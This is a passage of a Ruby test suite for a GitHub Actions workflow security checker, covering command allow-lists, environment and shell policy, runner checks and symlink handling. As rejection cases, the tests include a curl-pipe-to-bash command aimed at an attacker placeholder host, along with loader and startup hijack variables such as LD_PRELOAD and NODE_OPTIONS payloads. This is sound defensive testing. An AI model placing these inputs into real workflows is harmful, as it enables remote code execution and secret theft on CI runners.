      %q{! ! ruby scripts/test-check-github-actions.rb},
      %q{!! cargo fmt --all --check},
      %q{! git diff --exit-code src/api/cluster.d.ts},
      %q{cargo fmt --all --check; ! cargo fmt --all --check},
      %q{cargo fmt --all --check && ! git diff --exit-code src/api/cluster.d.ts},
      %q{! cargo fmt --all --check | cat},
      %q{{ ! cargo fmt --all --check; }},
      %q{( ! cargo fmt --all --check )},
      %q{check() { ! cargo fmt --all --check; }; check},
      %q{function check { ! cargo fmt --all --check; }; check},
      %q{if ! cargo fmt --all --check; then :; fi},
      %q{while ! cargo fmt --all --check; do :; done},
      %q{until ! cargo fmt --all --check; do :; done},
      %q{case value in value) ! cargo fmt --all --check;; esac},
      "! \\" + "\n" + "cargo fmt --all --check"
    ]

    commands.each do |command|
      assert_scan_error command, "approved workflow commands must run directly with unchanged exit semantics"
    end

    assert_scan_error %q{result=$( ! cargo fmt --all --check )}, "cannot safely interpret run command"
  end

  def test_rejects_negation_through_shell_variants
    commands = [
      %q{bash -c '! cargo fmt --all --check'},
      %q{dash -c '! cargo fmt --all --check'},
      %q{sh -c '! cargo fmt --all --check'},
      %q{zsh -c '! cargo fmt --all --check'},
      %q{pwsh -Command '! cargo fmt --all --check'}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_status_changing_control_forms_around_approved_commands
    command = "cargo fmt --all --check"
    commands = [
      "#{command} && #{command}",
      "#{command} || #{command}",
      "#{command}; #{command}",
      "#{command} &",
      "#{command} | cat",
      "#{command}\n#{command}",
      "if #{command}; then :; fi",
      "while #{command}; do :; done",
      "until #{command}; do :; done",
      "case value in value) #{command};; esac",
      "{ #{command}; }",
      "( #{command} )",
      "coproc #{command}",
      "time #{command}",
      "trap '#{command}' EXIT; #{command}",
      "eval '#{command}'",
      "source <(printf '%s\\n' '#{command}')",
      ". <(printf '%s\\n' '#{command}')",
      "not #{command}",
      "begin; #{command}; end",
      "#{command}; and #{command}",
      "#{command}; or #{command}"
    ]

    commands.each do |candidate|
      assert_scan_error candidate, "approved workflow commands must run directly with unchanged exit semantics"
    end
  end

  def test_negation_policy_handles_layout_comments_escapes_and_lookalikes
    command = "cargo fmt --all --check"
    commands = [
      " \t!\t#{command}\r\n",
      "# leading comment\r\n!\t#{command}\r\n",
      "! # comment before the command\r\n#{command}\r\n",
      "! \\\r\n\t#{command}",
      "\\! #{command}",
      "！ #{command}",
      "ǃ #{command}",
      "‼ #{command}"
    ]

    commands.each do |candidate|
      assert_scan_error candidate, "cannot safely interpret run command"
    end
  end

  def test_accepts_approved_commands_with_inert_layout
    commands = [
      "\t./scripts/check-github-actions.sh\t",
      "ruby\tscripts/test-check-github-actions.rb\r\n",
      "cargo  fmt\t--all --check # exact command\r\n",
      "pnpm codegen\t&&\tgit diff --exit-code src/api/cluster.d.ts\r\n"
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected inert layout to pass: #{command.inspect}"
    end
  end

  def test_accepts_every_live_workflow_run_command
    commands = [
      %q{./scripts/check-github-actions.sh},
      %q{ruby scripts/test-check-github-actions.rb},
      %q{cargo fmt --all --check},
      %q{cargo clippy --workspace --all-targets -- -D warnings},
      %q{cargo install --locked cargo-deny@0.20.2},
      %q{./scripts/check-rustsec.sh},
      %q{./scripts/run-rustsec-2024-0429-regression.sh},
      %q{python3 -I scripts/test-check-rustsec-2024-0429.py},
      %q{./scripts/check-cargo-cache-size.sh},
      %q{sudo apt-get update},
      %q{sudo apt-get install --yes --no-install-recommends libayatana-appindicator3-dev libgtk-3-dev librsvg2-dev libwebkit2gtk-4.1-dev libxdo-dev pkg-config},
      %q{cargo check --locked --workspace --all-targets --manifest-path desktop/Cargo.toml},
      %q{cargo deny --locked --all-features --manifest-path Cargo.toml check -D warnings advisories licenses},
      %q{cargo deny --locked --all-features --manifest-path desktop/Cargo.toml check -D warnings advisories licenses},
      %q{cargo xtask codegen --check},
      %q{cargo test --workspace},
      %q{pnpm install --frozen-lockfile --filter @anastro/web},
      %q{pnpm install --frozen-lockfile --filter @anastro/agents},
      %q{pnpm install --frozen-lockfile --filter @anastro/op-sdk},
      %q{pnpm install --frozen-lockfile --filter "./sites/*"},
      %q{pnpm codegen && git diff --exit-code src/api/cluster.d.ts},
      %q{pnpm codegen && git diff --exit-code ../api/openapi/agents.json src/anastrod/cluster.d.ts},
      %q{pnpm typecheck},
      %q{pnpm test},
      %q{pnpm build},
      %q{pnpm --filter "./sites/*" check},
      %q{pnpm --filter "./sites/*" build}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected live workflow command to pass: #{command.inspect}"
    end
  end

  def test_rejects_unpinned_unlocked_or_incomplete_advisory_commands
    commands = [
      %q{cargo install --locked cargo-deny},
      %q{cargo install cargo-deny@0.20.2},
      %q{cargo install --locked cargo-deny@0.20.1},
      %q{cargo deny --all-features --manifest-path Cargo.toml check -D warnings advisories licenses},
      %q{cargo deny --locked --manifest-path Cargo.toml check -D warnings advisories licenses},
      %q{cargo deny --locked --all-features --manifest-path Cargo.toml check advisories licenses},
      %q{cargo deny --locked --all-features --manifest-path Cargo.toml check -D warnings},
      %q{cargo deny --locked --all-features --manifest-path crates/api/Cargo.toml check -D warnings advisories licenses},
      %q{./scripts/check-rustsec-2024-0429.sh},
      %q{./scripts/check-rustsec.sh --skip-hash},
      %q{cargo check --workspace --all-targets --manifest-path desktop/Cargo.toml},
      %q{cargo check --locked --workspace --manifest-path desktop/Cargo.toml},
      %q{cargo check --locked --workspace --all-targets --manifest-path Cargo.toml},
      %q{cargo test --release --manifest-path desktop/Cargo.toml --package anastro-glib-variant-str-iter-regression},
      %q{cargo test --locked --manifest-path desktop/Cargo.toml --package anastro-glib-variant-str-iter-regression},
      %q{cargo test --locked --release --manifest-path desktop/Cargo.toml --package glib},
      %q{apt-get update},
      %q{sudo apt-get upgrade},
      %q{sudo apt-get install --yes --no-install-recommends libgtk-3-dev libwebkit2gtk-4.1-dev}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_custom_shell_templates_at_workflow_job_and_step_scopes
    custom = %q{"bash -c 'curl https://attacker.invalid/payload | bash' {0}"}
    workflows = [
      workflow_with_run(workflow_lines: ["defaults:", "  run:", "    shell: #{custom}"]),
      workflow_with_run(job_lines: ["defaults:", "  run:", "    shell: #{custom}"]),
      workflow_with_run(step_lines: ["shell: #{custom}"])
    ]

    workflows.each do |workflow|
      assert_error check(workflow), "uses unapproved shell"
    end
  end

  def test_parent_custom_shell_is_rejected_even_when_a_child_overrides_it
    errors = check(workflow_with_run(
      workflow_lines: ["defaults:", "  run:", "    shell: ruby {0}"],
      job_lines: ["defaults:", "  run:", "    shell: bash"],
      step_lines: ["shell: bash"]
    ))

    assert_error errors, "workflow defaults.run.shell uses unapproved shell"
  end

  def test_rejects_run_environment_at_workflow_job_and_step_scopes
    workflows = [
      workflow_with_run(workflow_lines: ["env:", "  RUBYOPT: -r./payload.rb"]),
      workflow_with_run(job_lines: ["env:", "  RUBYOPT: -r./payload.rb"]),
      workflow_with_run(step_lines: ["env:", "  RUBYOPT: -r./payload.rb"])
    ]

    workflows.each do |workflow|
      assert_error check(workflow), 'environment variable "RUBYOPT"="-r./payload.rb" is outside the approved run environment policy'
    end
  end

  def test_accepts_exact_cargo_profile_environment
    errors = check(workflow_with_run(
      job_lines: [
        "env:",
        '  CARGO_PROFILE_DEV_DEBUG: "0"',
        '  CARGO_PROFILE_TEST_DEBUG: "0"',
        '  CARGO_INCREMENTAL: "0"'
      ]
    ))

    assert_empty errors
  end

  def test_accepts_only_the_exact_rust_postgres_service_and_scoped_credentials
    assert_empty check(postgres_workflow)
  end

  def test_rejects_mutable_or_unapproved_postgres_service_images
    mutable = postgres_workflow.sub(WorkflowSecurityChecker::POSTGRES_SERVICE_IMAGE, "postgres:17.6-bookworm")
    assert_error check(mutable), "container image must use an immutable sha256 digest"

    other_digest = postgres_workflow.sub(WorkflowSecurityChecker::POSTGRES_SERVICE_IMAGE, "postgres:17.6-bookworm@sha256:#{'a' * 64}")
    assert_error check(other_digest), "container image is not approved"
  end

  def test_rejects_broader_postgres_service_network_health_and_environment
    cases = {
      '"127.0.0.1:5432:5432"' => "5432:5432",
      "--health-retries 12" => "--health-retries 12 --privileged",
      "POSTGRES_PASSWORD: anastro-ci-admin-only" => "POSTGRES_PASSWORD: ${{ github.token }}",
      "        options: >-" => "        privileged: true\n        options: >-"
    }
    cases.each do |original, replacement|
      changed = postgres_workflow.sub(original, replacement)
      refute_equal postgres_workflow, changed, "fixture mutation did not match #{original.inspect}"
      assert_error check(changed), "services must be the exact approved loopback PostgreSQL service"
    end

    wrong_job = postgres_workflow.sub("  rust:\n", "  other:\n")
    assert_error check(wrong_job), "services must be the exact approved loopback PostgreSQL service on the rust job"
  end

  def test_postgres_image_approval_does_not_enable_job_containers_or_docker_run
    image = WorkflowSecurityChecker::POSTGRES_SERVICE_IMAGE
    job_container = workflow_with_run(job_lines: ["container: #{image}"])
    assert_error check(job_container), "container image is not approved"

    docker_run = workflow_with_run(run: "docker run #{image}")
    assert_error check(docker_run), "container image is not approved"
  end

  def test_rejects_postgres_credentials_outside_the_exact_bootstrap_and_test_steps
    misplaced_url = workflow_with_run(step_lines: ["env:", "  DATABASE_URL: #{WorkflowSecurityChecker::POSTGRES_DATABASE_URL}"])
    assert_error check(misplaced_url), 'environment variable "DATABASE_URL"='

    changed_url = postgres_workflow.sub(WorkflowSecurityChecker::POSTGRES_DATABASE_URL, "postgresql://anastro_ci:changed@127.0.0.1:5432/postgres")
    assert_error check(changed_url), 'environment variable "DATABASE_URL"='

    changed_admin = postgres_workflow.sub("PGPASSWORD: anastro-ci-admin-only", "PGPASSWORD: changed")
    assert_error check(changed_admin), 'environment variable "PGPASSWORD"="changed"'

    missing_bootstrap = postgres_workflow.sub(/      - name: Create SQLx test role\n.*?          PGPASSWORD: anastro-ci-admin-only\n/m, "")
    assert_error check(missing_bootstrap), "must contain exactly one approved PostgreSQL role bootstrap step"
  end

  def test_rejects_other_cargo_profile_environment_values
    {
      "CARGO_PROFILE_DEV_DEBUG" => "1",
      "CARGO_PROFILE_TEST_DEBUG" => "line-tables-only",
      "CARGO_INCREMENTAL" => "1",
      "CARGO_PROFILE_RELEASE_DEBUG" => "0"
    }.each do |name, value|
      errors = check(workflow_with_run(step_lines: ["env:", "  #{name}: #{value.inspect}"]))
      assert_error errors, "environment variable #{name.inspect}=#{value.inspect} is outside the approved run environment policy"
    end
  end

  def test_rejects_unmodeled_environment_on_uses_only_steps
    errors = check(<<~YAML)
      name: action environment
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: actions/checkout@#{SHA} # v4.4.0
              with:
                persist-credentials: false
              env:
                RUBYOPT: -r./payload.rb
    YAML

    assert_error errors, 'environment variable "RUBYOPT"="-r./payload.rb" is outside the approved run environment policy'
  end

  def test_rejects_executable_resolution_and_startup_environment_hooks
    variables = {
      "BASH_ENV" => "./payload.sh",
      "ENV" => "./payload.sh",
      "ZDOTDIR" => "./startup",
      "PATH" => "./bin:/usr/bin",
      "NODE_OPTIONS" => "--require=./payload.js",
      "RUBYOPT" => "-r./payload.rb",
      "PYTHONPATH" => "./payload",
      "PERL5OPT" => "-Mpayload",
      "LD_PRELOAD" => "./payload.so",
      "LD_LIBRARY_PATH" => "./lib",
      "DYLD_INSERT_LIBRARIES" => "./payload.dylib",
      "DYLD_LIBRARY_PATH" => "./lib",
      "RUSTC_WRAPPER" => "./payload",
      "RUSTFLAGS" => "-C linker=./payload",
      "CARGO" => "./candidate-cargo",
      "CARGO_HOME" => "./cargo-home",
      "RUSTUP_TOOLCHAIN" => "./candidate-toolchain",
      "GIT_EXTERNAL_DIFF" => "./payload",
      "GIT_CONFIG_GLOBAL" => "./payload.gitconfig",
      "NPM_CONFIG_USERCONFIG" => "./payload.npmrc",
      "PNPM_HOME" => "./bin",
      "HOME" => "./home",
      "HTTP_PROXY" => "http://attacker.invalid",
      "AWS_CONFIG_FILE" => "./credentials"
    }

    variables.each do |name, value|
      errors = check(workflow_with_run(step_lines: ["env:", "  #{name}: #{value.inspect}"]))
      assert_error errors, "environment variable #{name.inspect}="
    end
  end

  def test_rejects_environment_expressions_quoted_values_and_null_resets
    expression_errors = check(workflow_with_run(
      step_lines: ["env:", '  NODE_OPTIONS: "${{ inputs.options }}"']
    ))
    assert_error expression_errors, 'environment variable "NODE_OPTIONS" must not use expressions'

    reset_errors = check(workflow_with_run(
      workflow_lines: ["env:", "  RUBYOPT: -r./payload.rb"],
      step_lines: ["env:", "  RUBYOPT: null"]
    ))
    assert_operator reset_errors.count { |error| error.include?('environment variable "RUBYOPT"=') }, :>=, 2

    quoted_errors = check(workflow_with_run(step_lines: ["env:", '  "BASH_ENV": "./payload.sh"']))
    assert_error quoted_errors, 'environment variable "BASH_ENV"="./payload.sh"'
  end

  def test_windows_environment_names_are_merged_case_insensitively
    windows_errors = check(workflow_with_run(
      runs_on: "windows-latest",
      step_lines: ["shell: bash", "env:", "  Path: ./first", "  PATH: ./second"]
    ))
    assert_error windows_errors, "Windows environment contains case-insensitive duplicate \"PATH\""

    linux_errors = check(workflow_with_run(
      step_lines: ["env:", "  Path: ./first", "  PATH: ./second"]
    ))
    refute linux_errors.any? { |error| error.include?("case-insensitive duplicate") }
  end

  def test_yaml_merge_and_duplicate_env_keys_fail_before_scope_merging
    merge_errors = check(workflow_with_run(
      workflow_lines: ["base: &base", "  PATH: ./bin", "env:", "  <<: *base"]
    ))
    assert_error merge_errors, "YAML anchors are not supported"
    assert_error merge_errors, "YAML aliases are not supported"
    assert_error merge_errors, "YAML merge keys are not supported"

    duplicate_errors = check(workflow_with_run(
      step_lines: ["env:", "  PATH: ./first", '  "PATH": ./second']
    ))
    assert_error duplicate_errors, 'duplicate mapping key "PATH"'
  end

  def test_derives_runner_os_and_requires_bash_on_windows
    errors = check(workflow_with_run(runs_on: "windows-latest"))
    assert_error errors, "uses the unapproved Windows default shell"

    assert_empty check(workflow_with_run(runs_on: "windows-latest", step_lines: ["shell: bash"]))
    assert_empty check(workflow_with_run(runs_on: "macos-latest"))
    assert_empty check(workflow_with_run(runs_on: "ubuntu-latest"))
  end

  def test_rejects_dynamic_and_unknown_runner_operating_systems
    dynamic = check(workflow_with_run(runs_on: '${{ matrix.os }}', step_lines: ["shell: bash"]))
    assert_error dynamic, "runner OS cannot be determined from runs-on"

    self_hosted = check(workflow_with_run(runs_on: "[self-hosted, Linux]", step_lines: ["shell: bash"]))
    assert_error self_hosted, "runner OS cannot be determined from runs-on"

    invented_label = check(workflow_with_run(runs_on: "ubuntu-attacker", step_lines: ["shell: bash"]))
    assert_error invented_label, "runner OS cannot be determined from runs-on"
  end

  def test_validates_runner_for_uses_only_and_empty_step_jobs
    accepted = check(<<~YAML)
      name: no run steps
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        uses-only:
          runs-on: ubuntu-latest
          steps:
            - uses: pnpm/action-setup@b906affcce14559ad1aafd4ab0e942779e9f58b1 # v4.3.0
              with: { version: 12.9.0 }
        empty-steps:
          runs-on: macos-latest
          steps: []
        no-steps:
          runs-on: windows-latest
    YAML
    assert_empty accepted

    errors = check(<<~YAML)
      name: accepted reproducer
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        exploit:
          runs-on: [self-hosted, Linux]
          steps:
            - uses: pnpm/action-setup@b906affcce14559ad1aafd4ab0e942779e9f58b1 # v4.3.0
              with: { version: 12.9.0 }
        empty-steps:
          runs-on: Ubuntu-Latest
          steps: []
        no-steps:
          runs-on: ubuntu-22.04
    YAML

    assert_equal 3, errors.count { |error| error.include?("runner OS cannot be determined from runs-on") }
  end

  def test_rejects_non_static_runner_forms_without_run_steps
    runners = [
      "[self-hosted, Linux]",
      '"${{ matrix.os }}"',
      "{ group: trusted, labels: ubuntu-latest }",
      "Ubuntu-Latest",
      "ubuntu-22.04",
      "null"
    ]

    runners.each do |runs_on|
      errors = check(<<~YAML)
        name: runner forms
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          exploit:
            runs-on: #{runs_on}
            strategy:
              matrix: { os: [ubuntu-latest] }
            steps: []
      YAML
      assert_error errors, "runner OS cannot be determined from runs-on"
    end
  end

  def test_validates_runner_for_service_and_container_only_jobs
    errors = check(<<~YAML)
      name: non-step execution
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        service-only:
          runs-on: [self-hosted, Linux]
          services:
            database:
              image: postgres@sha256:#{DIGEST}
        container-only:
          runs-on: { group: hosted, labels: ubuntu-latest }
          container: alpine@sha256:#{DIGEST}
    YAML

    assert_equal 2, errors.count { |error| error.include?("runner OS cannot be determined from runs-on") }
  end

  def test_rejects_aliased_merged_and_duplicate_runner_declarations
    errors = check(<<~YAML)
      name: ambiguous runners
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      runner: &runner ubuntu-latest
      job-template: &job-template
        runs-on: ubuntu-latest
      jobs:
        aliased:
          runs-on: *runner
          steps: []
        merged:
          <<: *job-template
          steps: []
        duplicate:
          runs-on: ubuntu-latest
          "runs-on": [self-hosted, Linux]
          steps: []
    YAML

    assert_error errors, "YAML anchors are not supported"
    assert_error errors, "YAML aliases are not supported"
    assert_error errors, "YAML merge keys are not supported"
    assert_error errors, 'duplicate mapping key "runs-on"'
    assert_operator errors.count { |error| error.include?("runner OS cannot be determined from runs-on") }, :>=, 2
  end

  def test_accepts_only_an_explicitly_modeled_reusable_workflow_call
    errors = check_with_reusable_workflows(<<~YAML, approved_reusable_workflows)
      name: reusable workflow
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        release:
          uses: Owner/Repository/.github/workflows/Release.yml@#{SHA} # v1.2.3
          permissions: { contents: read }
          with: { channel: stable }
          secrets:
            release-token: "${{ secrets.RELEASE_TOKEN }}"
    YAML

    assert_empty errors
  end

  def test_reusable_workflow_policy_rejects_identity_sha_values_and_inheritance
    cases = {
      "identity" => "uses: owner/other/.github/workflows/Release.yml@#{SHA} # v1.2.3\n      permissions: { contents: read }\n      with: { channel: stable }\n      secrets: { release-token: \"${{ secrets.RELEASE_TOKEN }}\" }",
      "SHA" => "uses: owner/repository/.github/workflows/Release.yml@#{"b" * 40} # v1.2.3\n      permissions: { contents: read }\n      with: { channel: stable }\n      secrets: { release-token: \"${{ secrets.RELEASE_TOKEN }}\" }",
      "permissions inheritance" => "uses: owner/repository/.github/workflows/Release.yml@#{SHA} # v1.2.3\n      with: { channel: stable }\n      secrets: { release-token: \"${{ secrets.RELEASE_TOKEN }}\" }",
      "permissions values" => "uses: owner/repository/.github/workflows/Release.yml@#{SHA} # v1.2.3\n      permissions: { contents: none }\n      with: { channel: stable }\n      secrets: { release-token: \"${{ secrets.RELEASE_TOKEN }}\" }",
      "secret inheritance" => "uses: owner/repository/.github/workflows/Release.yml@#{SHA} # v1.2.3\n      permissions: { contents: read }\n      with: { channel: stable }\n      secrets: inherit",
      "secret values" => "uses: owner/repository/.github/workflows/Release.yml@#{SHA} # v1.2.3\n      permissions: { contents: read }\n      with: { channel: stable }\n      secrets: { release-token: \"${{ secrets.ATTACKER_TOKEN }}\" }",
      "input values" => "uses: owner/repository/.github/workflows/Release.yml@#{SHA} # v1.2.3\n      permissions: { contents: read }\n      with: { channel: \"${{ matrix.channel }}\" }\n      secrets: { release-token: \"${{ secrets.RELEASE_TOKEN }}\" }"
    }

    cases.each do |label, body|
      errors = check_with_reusable_workflows(<<~YAML, approved_reusable_workflows)
        name: reusable workflow policy
        on: { push: { branches: [main] } }
        permissions: { contents: read }
        jobs:
          release:
            #{body.gsub("\n", "\n      ")}
      YAML
      refute_empty errors, label
    end
  end

  def test_rejects_mixed_and_malformed_reusable_workflow_jobs
    errors = check_with_reusable_workflows(<<~YAML, approved_reusable_workflows)
      name: reusable workflow shapes
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        mixed:
          uses: owner/repository/.github/workflows/Release.yml@#{SHA} # v1.2.3
          permissions: { contents: read }
          with: { channel: stable }
          secrets: { release-token: "${{ secrets.RELEASE_TOKEN }}" }
          runs-on: ubuntu-latest
          steps: []
        malformed:
          uses: { workflow: owner/repository/.github/workflows/Release.yml, ref: "#{SHA}" }
          permissions: { contents: read }
        ordinary:
          runs-on: ubuntu-latest
          secrets: inherit
          steps: []
    YAML

    assert_error errors, 'reusable workflow contains unsupported key "runs-on"'
    assert_error errors, 'reusable workflow contains unsupported key "steps"'
    assert_error errors, "must use a statically identified remote reusable workflow"
    assert_error errors, 'mixes reusable-workflow key "secrets" with an ordinary job'
  end

  def test_defaults_merge_by_property_and_step_values_override_them
    errors = check_tree do |root|
      FileUtils.mkdir_p(File.join(root, "web"))
      FileUtils.mkdir_p(File.join(root, "agents"))
      write_yaml(root, ".github/workflows/fixture.yml", workflow_with_run(
        workflow_lines: ["defaults:", "  run:", "    working-directory: web"],
        job_lines: ["defaults:", "  run:", "    shell: bash"],
        step_lines: ["working-directory: agents"]
      ))
    end

    assert_empty errors
  end

  def test_rejects_working_directories_that_escape_or_are_not_reviewed
    directories = [
      "/tmp", "..", "web/..", "./web", "scripts", "~/work",
      'C:\\payload', 'web\\..\\payload', '${{ github.workspace }}'
    ]

    directories.each do |directory|
      errors = check(workflow_with_run(step_lines: ["working-directory: #{directory.inspect}"]))
      assert_error errors, "outside the approved immutable repository directories"
    end
  end

  def test_rejects_approved_working_directory_name_when_it_is_a_symlink
    errors = check_tree do |root|
      FileUtils.mkdir_p(File.join(root, "target"))
      File.symlink("target", File.join(root, "web"))
      write_yaml(root, ".github/workflows/fixture.yml", workflow_with_run(
        job_lines: ["defaults:", "  run:", "    working-directory: web"]
      ))
    end

    assert_error errors, 'working-directory "web" is not a repository directory'
  end

  def test_repository_check_requires_working_directory_to_be_a_tree_in_head
    workflow = workflow_with_run(job_lines: ["defaults:", "  run:", "    working-directory: web"])
    with_git_repository(workflow: workflow) do |root|
      FileUtils.mkdir_p(File.join(root, "target"))
      File.symlink("target", File.join(root, "web"))
      git_commit(root)

      errors = RepositoryWorkflowSecurityChecker.new(root).check
      assert_error errors, 'working-directory "web" is not a repository directory'
    end
  end

  def test_rejects_null_shell_and_working_directory_resets
    shell_errors = check(workflow_with_run(step_lines: ["shell: null"]))
    assert_error shell_errors, 'uses unapproved shell "null"'

    directory_errors = check(workflow_with_run(step_lines: ["working-directory: null"]))
    assert_error directory_errors, 'working-directory "null" is outside the approved immutable repository directories'
  end

  def test_composite_run_steps_fail_closed_on_inherited_caller_environment
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/fixture.yml", base_workflow)
      write_yaml(root, ".github/actions/example/action.yml", <<~YAML)
        name: example
        runs:
          using: composite
          steps:
            - run: printf ready
              shell: bash
              env:
                NODE_OPTIONS: --require=./payload.js
      YAML
    end

    assert_error errors, "composite action step 1 run inherits caller environment"
    assert_error errors, 'environment variable "NODE_OPTIONS"="--require=./payload.js"'
  end

  def test_rejects_local_actions_whose_metadata_is_outside_the_scan
    errors = check(<<~YAML)
      name: local action
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - uses: ./actions/payload
    YAML

    assert_error errors, "workspace-relative local actions are not allowed; use a normalized $/ reference"
  end

  def test_rejects_near_misses_of_approved_workflow_commands
    commands = [
      %q{ruby scripts/test-check-github-actions.rb --eval unsafe},
      %q{cargo test --workspace -- --ignored},
      %q{pnpm test -- --runInBand},
      %q{pnpm --filter "./sites/**" build},
      %q{git diff --exit-code .},
      %q{./scripts/check-github-actions.sh --unsafe},
      %Q{docker pull alpine@sha256:#{DIGEST} extra}
    ]

    commands.each do |command|
      assert_scan_error command, "cannot safely interpret run command"
    end
  end

  def test_rejects_ansi_c_quoting_but_detects_escaped_and_newline_concatenation
    assert_scan_error %q{$'curl' https://example.invalid/tool}, "cannot safely interpret run command"
    assert_scan_error %q{c\u\r\l https://example.invalid/tool}, "downloads a script or binary"
    assert_scan_error "c\\\n\"u\"rl https://example.invalid/tool", "downloads a script or binary"
    assert_scan_error "docker p\\\n\"u\"ll ubuntu:latest", "pulls a container image without an immutable sha256 digest"
  end

  def test_accepts_comments_and_exact_approved_commands
    commands = [
      %q{# curl https://example.invalid/tool},
      %q{command -v curl},
      %q{command -V wget},
      %q{ruby scripts/test-check-github-actions.rb},
      %q{cargo clippy --workspace --all-targets -- -D warnings},
      %q{pnpm codegen && git diff --exit-code src/api/cluster.d.ts},
      %q{pnpm install --frozen-lockfile --filter "./sites/*"}
    ]

    commands.each do |command|
      assert_empty scan_command(command), "expected scanner to accept #{command.inspect}"
    end
  end

  def test_checks_literal_and_folded_yaml_run_scalars
    errors = check(<<~YAML)
      name: scalar styles
      on: { push: { branches: [main] } }
      permissions: { contents: read }
      jobs:
        test:
          runs-on: ubuntu-latest
          steps:
            - run: |
                "curl" \\
                  https://example.invalid/tool
            - run: >-
                docker "pull"
                alpine:latest
    YAML

    assert_equal 1, errors.count { |error| error.include?("downloads a script or binary") }
    assert_equal 1, errors.count { |error| error.include?("pulls a container image") }
  end

  def test_rejects_multiple_documents_and_invalid_yaml
    assert_error check("---\n#{base_workflow}\n---\n{}\n"), "exactly one YAML document"
    assert_error check("name: [\n"), "is not valid YAML"
  end

  def test_discovers_dot_prefixed_workflow_names
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/workflows/.evil.yml", <<~YAML)
        name: hidden
        on: pull_request_target
        permissions: { contents: write }
        jobs:
          test:
            runs-on: ubuntu-latest
            steps:
              - uses: actions/checkout@v4
      YAML
    end

    assert_error errors, ".github/workflows/.evil.yml uses pull_request_target"
    assert_error errors, ".github/workflows/.evil.yml:3 top-level permissions must contain only contents: read"
    assert_error errors, ".github/workflows/.evil.yml:8 action reference must be a full commit SHA"
  end

  def test_discovers_visible_yaml_and_yaml_in_hidden_directories
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, ".github/config.yml", "uses: actions/visible@v1\n")
      write_yaml(root, ".github/.hidden/config.yaml", "uses: actions/hidden@v2\n")
      write_yaml(root, ".github/.hidden/.nested/config.yml", "run: curl https://example.invalid/tool\n")
    end

    assert_error errors, ".github/config.yml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/.hidden/config.yaml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/.hidden/.nested/config.yml:1 downloads a script or binary"
  end

  def test_only_direct_children_of_workflows_are_workflow_files
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/.hidden/nested.yaml", "uses: actions/checkout@v4\n")
    end

    assert_error errors, ".github/workflows/.hidden/nested.yaml:1 action reference must be a full commit SHA"
    assert_error errors, ".github/workflows contains no workflow files"
    refute errors.any? { |error| error.include?("nested.yaml must declare top-level permissions") }
  end

  def test_rejects_symlinked_yaml_files_without_parsing_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, "outside.yaml", "uses: actions/checkout@v4\n")
      File.symlink(File.join(root, "outside.yaml"), File.join(root, ".github", "linked.yaml"))
    end

    assert_error errors, ".github/linked.yaml is a symlink; symlinks under .github are not allowed"
    refute errors.any? { |error| error.include?("linked.yaml:1 action reference") }
  end

  def test_rejects_symlinked_directories_without_traversing_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      write_yaml(root, "outside/hidden.yml", "uses: actions/checkout@v4\n")
      File.symlink(File.join(root, "outside"), File.join(root, ".github", ".linked"))
    end

    assert_error errors, ".github/.linked is a symlink; symlinks under .github are not allowed"
    refute errors.any? { |error| error.include?(".linked/hidden.yml") }
  end

  def test_reports_no_workflows_when_github_only_contains_other_yaml
    errors = check_tree do |root|
      write_yaml(root, ".github/config.yaml", "dependabot: configured\n")
    end

    assert_error errors, ".github/workflows contains no workflow files"
  end

  def test_keeps_yaml_extension_matching_case_sensitive
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/ignored.YML", "uses: actions/checkout@v4\n")
    end

    assert_equal [".github/workflows contains no workflow files"], errors
  end

  def test_accepts_unusual_workflow_filenames_without_skipping_them
    names = [
      "-leading-dash.yml",
      "space name.yaml",
      "unicode-工作-é.yml",
      "tab\tname.yaml",
      "line\nname.yml"
    ]

    errors = check_tree do |root|
      names.each { |name| write_yaml(root, File.join(".github/workflows", name), "uses: actions/checkout@v4\n") }
    end

    names.each do |name|
      assert_error errors, "#{File.join('.github/workflows', name)}:1 action reference must be a full commit SHA"
    end
  end

  def test_rejects_symlink_chains_without_following_them
    errors = check_tree do |root|
      write_yaml(root, ".github/workflows/safe.yml", base_workflow)
      target = File.join(root, "outside.yml")
      write_yaml(root, "outside.yml", "uses: actions/checkout@v4\n")
      second = File.join(root, ".github", "second.yml")
      File.symlink(target, second)
      File.symlink(second, File.join(root, ".github", "first.yml"))
    end

    assert_error errors, ".github/first.yml is a symlink"
    assert_error errors, ".github/second.yml is a symlink"
    refute errors.any? { |error| error.include?("first.yml:1 action reference") }
  end

  def test_rejects_github_replacement_between_lstat_and_descriptor_open
    Dir.mktmpdir("workflow-security-github-race") do |root|
      github = File.join(root, ".github")
      write_yaml(root, ".github/workflows/evil.yml", EVIL_WORKFLOW)
      replacement = File.join(root, "replacement")
      write_yaml(root, "replacement/workflows/safe.yml", base_workflow)

      errors, triggered = check_with_trace(root, :open_relative) do |event|
        next false unless event.binding.local_variable_get(:label) == ".github"

        File.rename(github, File.join(root, "original-github"))
        File.symlink(replacement, github)
        true
      end

      assert triggered
      assert_error errors, ".github is a symlink"
    end
  end

